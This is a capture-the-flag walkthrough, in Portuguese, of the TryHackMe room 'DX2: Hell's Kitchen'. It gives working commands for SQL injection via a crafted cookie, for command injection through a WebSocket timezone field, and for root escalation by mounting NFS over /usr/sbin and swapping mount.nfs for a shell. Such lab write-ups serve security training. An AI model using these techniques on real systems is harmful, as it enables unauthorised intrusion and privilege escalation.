# DX2: Hell's Kitchen

Sala: [DX2: Hell's Kitchen](https://tryhackme.com/room/dx2hellskitchen) · Categoria: Challenge · Dificuldade: Hard

## Preparação

Inicie a Lab Machine e conecte a Kali local à VPN. Substitua `<IP>` pelo endereço exibido na sua instância. Há dois serviços HTTP: o hotel na porta 80 e o correio na 4346. Os auxiliares abaixo usam `requests`, `base58` e `websocket-client`; instale essas dependências em um ambiente virtual.

```bash
IP='<IP>'
nmap -Pn -sV -p80,4346 "$IP"
python3 -m venv .venv
.venv/bin/pip install requests base58 websocket-client
curl -fsS "http://$IP/static/new-booking.js"
```

O JavaScript de `/new-booking` envia o cookie `BOOKING_KEY` para `/api/booking-info`. O cookie contém um identificador codificado em Base58. O [auxiliar SQLi](scripts/dx2_sqli.py) cria um cookie para a própria instância e consulta, com `UNION SELECT` de duas colunas, o esquema SQLite e a tabela `email_access`.

```bash
.venv/bin/python scripts/dx2_sqli.py "$IP" schema
.venv/bin/python scripts/dx2_sqli.py "$IP" email
```

Anote `email_username` e `email_password` da conta com acesso ao correio. As senhas e flags variam conforme a instância; não use valores de outra execução.

## Tarefa 1, pergunta 1 - What is the Web Flag?

Entre em `http://<IP>:4346/` com as credenciais da tabela `email_access`. Em `/mail`, inspecione a linha da mensagem de `JReyes` e seu atributo `data-id`. O JavaScript dessa página busca `/api/message?message_id=<ID>` e decodifica o corpo Base64. É possível reproduzir a leitura com a sessão HTTP:

```bash
MAIL_USER='<email_username>'
MAIL_PASS='<email_password>'
curl -sS -c dx2-cookies.txt \
  --data-urlencode "user_name=$MAIL_USER" \
  --data-urlencode "pass_word=$MAIL_PASS" \
  "http://$IP:4346/" >/dev/null
curl -sS -b dx2-cookies.txt "http://$IP:4346/mail" | grep -B3 -A3 JReyes
curl -sS -b dx2-cookies.txt \
  "http://$IP:4346/api/message?message_id=<ID>" | base64 -d
```

Leia a flag no texto decodificado.

Resposta: `thm{adb...}`

## Tarefa 1, pergunta 2 - What is the User Flag?

O código de `/mail` abre `/ws` e envia o fuso horário. Esse valor chega a um comando do sistema. O [auxiliar WebSocket](scripts/dx2_ws.py) demonstra a injeção com `UTC;` antes do comando e `;#` após ele. Nesta instância, o serviço recusou comandos acima de **25 caracteres**; caminhos longos podem ser abreviados com glob. Consulte o arquivo de trabalho de `gilbert` e a nota em `/srv` para obter as senhas necessárias.

```bash
.venv/bin/python scripts/dx2_ws.py "$IP" "$MAIL_USER" "$MAIL_PASS" \
  'cat /home/gilbert/h*;#'
.venv/bin/python scripts/dx2_ws.py "$IP" "$MAIL_USER" "$MAIL_PASS" \
  'cat /srv/.dad;#'
```

Para comandos longos, o [auxiliar de envio em blocos](scripts/dx2_stage.py) codifica um script local em Base64, envia blocos de oito caracteres pelo WebSocket e o executa no alvo. Prepare um script temporário, substituindo `<SANDRA_PASSWORD>` pelo valor indicado na nota. `script` cria o terminal necessário para `su`; a espera curta permite que o prompt de senha apareça antes do envio.

```bash
cat > dx2-user.sh <<'SH'
{ sleep 2; printf '%s\n' '<SANDRA_PASSWORD>'; } |
  script -q -c 'su sandra -c "cat /home/sandra/user.txt"' /dev/null
SH
.venv/bin/python scripts/dx2_stage.py "$IP" "$MAIL_USER" "$MAIL_PASS" dx2-user.sh
```

Resposta: `thm{5b2...}`

## Tarefa 1, pergunta 3 - What is the Root Flag?

No diretório de `sandra`, `Pictures/boss.jpg` contém visualmente a senha de `jojo`. Use o mesmo mecanismo para ler o arquivo como `sandra`, salvando a saída para não despejar o JPEG no terminal. Troque `<SANDRA_PASSWORD>` no script e abra a imagem decodificada.

```bash
cat > dx2-image.sh <<'SH'
{ sleep 2; printf '%s\n' '<SANDRA_PASSWORD>'; } |
  script -q -c 'su sandra -c "base64 -w0 /home/sandra/Pictures/boss.jpg; echo"' /dev/null
SH
.venv/bin/python scripts/dx2_stage.py "$IP" "$MAIL_USER" "$MAIL_PASS" \
  dx2-image.sh --output dx2-image.raw
grep '^/9j/' dx2-image.raw | tr -d '\r' | base64 -d > boss.jpg
```

Entre como `jojo` com a senha exibida na imagem e consulte `sudo -l`. A permissão concedida é `(root) /usr/sbin/mount.nfs`. O procedimento abaixo monta um compartilhamento NFS gravável sobre `/usr/sbin`, substitui `mount.nfs` por uma cópia do `/bin/sh` **do alvo** e invoca o caminho autorizado pelo `sudo`.

Se a Kali está no WSL e usa a VPN do Windows, publique temporariamente o NFS da Kali pelas portas 80 e 443 do IP VPN do Windows. O teste nesta sala exigiu NFSv3; `vers=4` retornou `Protocol not supported` no alvo. Na Kali, obtenha o gateway WSL (`WIN_GW`), que é a origem vista pelo servidor NFS ao atravessar o relay:

```bash
KALI_IP=$(hostname -I | awk '{print $1}')
WIN_GW=$(ip route | awk '/default/ {print $3; exit}')
sudo apt-get install -y nfs-kernel-server
sudo mkdir -p /tmp/dx2-share /etc/exports.d
sudo chmod 0777 /tmp/dx2-share
printf '/tmp/dx2-share %s(rw,sync,no_subtree_check,fsid=0,insecure)\n' "$WIN_GW" |
  sudo tee /etc/exports.d/dx2.exports
sudo modprobe nfsd
sudo mountpoint -q /proc/fs/nfsd || sudo mount -t nfsd nfsd /proc/fs/nfsd
sudo systemctl start rpcbind
sudo rpc.mountd -p 20048
sudo rpc.nfsd --port 2049 4
sudo exportfs -ra
rpcinfo -p 127.0.0.1 | grep -E 'mountd|nfs'
```

No Windows, descubra o endereço do adaptador OpenVPN com `Get-NetIPAddress` e execute **duas instâncias** do [relay TCP](scripts/dx2_nfs_relay.py), uma para `mountd` e outra para NFS. Substitua `<VPN_IP>`, `<KALI_IP>` e `<IP>` pelos endereços vistos na sua sessão. Deixe os dois processos ativos apenas até ler a flag.

```powershell
Get-NetIPAddress -AddressFamily IPv4 | Where-Object InterfaceAlias -match 'OpenVPN'
python scripts/dx2_nfs_relay.py <VPN_IP> 80 <KALI_IP> 20048 <IP>
# Em outro terminal PowerShell:
python scripts/dx2_nfs_relay.py <VPN_IP> 443 <KALI_IP> 2049 <IP>
```

Agora prepare o script a enviar pelo WebSocket. Substitua **as três ocorrências** de `<JOJO_PASSWORD>` e `<VPN_IP>` pelos valores da instância. A primeira senha autentica `su`; as outras duas alimentam `sudo -S`. O primeiro comando monta a exportação sobre `/usr/sbin` como NFSv3, usando as portas encaminhadas. O segundo copia o shell para o nome permitido pelo `sudo`. O último executa um script curto como root para ler `root.txt`.

```bash
cat > dx2-root.sh <<'SH'
printf 'cat /root/root.txt\n' >/tmp/dx2-read.sh
{ sleep 2; printf '%s\n' '<JOJO_PASSWORD>'; } |
  script -q -c 'su jojo -c "echo <JOJO_PASSWORD> | sudo -S /usr/sbin/mount.nfs -o vers=3,proto=tcp,port=443,mountproto=tcp,mountport=80,nolock <VPN_IP>:/tmp/dx2-share /usr/sbin; cp /bin/sh /usr/sbin/mount.nfs; echo <JOJO_PASSWORD> | sudo -S /usr/sbin/mount.nfs /tmp/dx2-read.sh"' /dev/null
SH
.venv/bin/python scripts/dx2_stage.py "$IP" "$MAIL_USER" "$MAIL_PASS" dx2-root.sh
```

Após registrar a flag, encerre a Lab Machine. Pare os dois relays no Windows, remova a exportação temporária e pare o NFS na Kali.

```bash
sudo rm -f /etc/exports.d/dx2.exports /tmp/dx2-share/mount.nfs
sudo exportfs -ra
sudo rpc.nfsd 0
sudo pkill -x rpc.mountd
sudo rmdir /tmp/dx2-share
```

Resposta: `thm{7f6...}`

## Tarefa 2, pergunta 1 - Thanks!

Leia os créditos da sala e confirme a tarefa.

Resposta: sem entrada; clique em **Check**.

## Arquivos auxiliares

- [dx2_sqli.py](scripts/dx2_sqli.py): consulta o esquema SQLite e a tabela de credenciais via cookie Base58.
- [dx2_ws.py](scripts/dx2_ws.py): executa comandos curtos pelo WebSocket do correio.
- [dx2_stage.py](scripts/dx2_stage.py): envia scripts maiores em blocos dentro do limite do WebSocket.
- [dx2_nfs_relay.py](scripts/dx2_nfs_relay.py): encaminha `mountd` e NFS do IP VPN do Windows para a Kali WSL.
